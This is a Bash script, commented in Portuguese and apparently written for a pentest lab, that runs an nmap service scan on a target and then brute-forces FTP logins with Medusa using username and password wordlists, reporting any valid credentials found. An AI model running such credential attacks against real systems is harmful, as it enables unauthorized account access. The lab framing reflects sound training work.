#!/usr/bin/env bash
# =============================================================
# Reconhecimento + Força bruta FTP com Medusa
# Uso APENAS em laboratório isolado e autorizado.
# Uso: ./01_recon_e_ftp.sh <IP_ALVO>
# =============================================================
set -euo pipefail

ALVO="${1:-192.168.56.102}"
DIR="$(cd "$(dirname "$0")/.." && pwd)"

echo "[*] Reconhecimento em ${ALVO}..."
nmap -sV -p 21,80,139,445 "${ALVO}" -oN "${DIR}/images/nmap_scan.txt"

echo "[*] Iniciando força bruta FTP..."
medusa -h "${ALVO}" \
       -U "${DIR}/wordlists/usuarios.txt" \
       -P "${DIR}/wordlists/senhas.txt" \
       -M ftp -t 4 -f \
       -O "${DIR}/images/resultado_ftp.log"

echo "[+] Concluído. Credenciais válidas (se houver):"
grep "SUCCESS" "${DIR}/images/resultado_ftp.log" || echo "    Nenhuma encontrada."
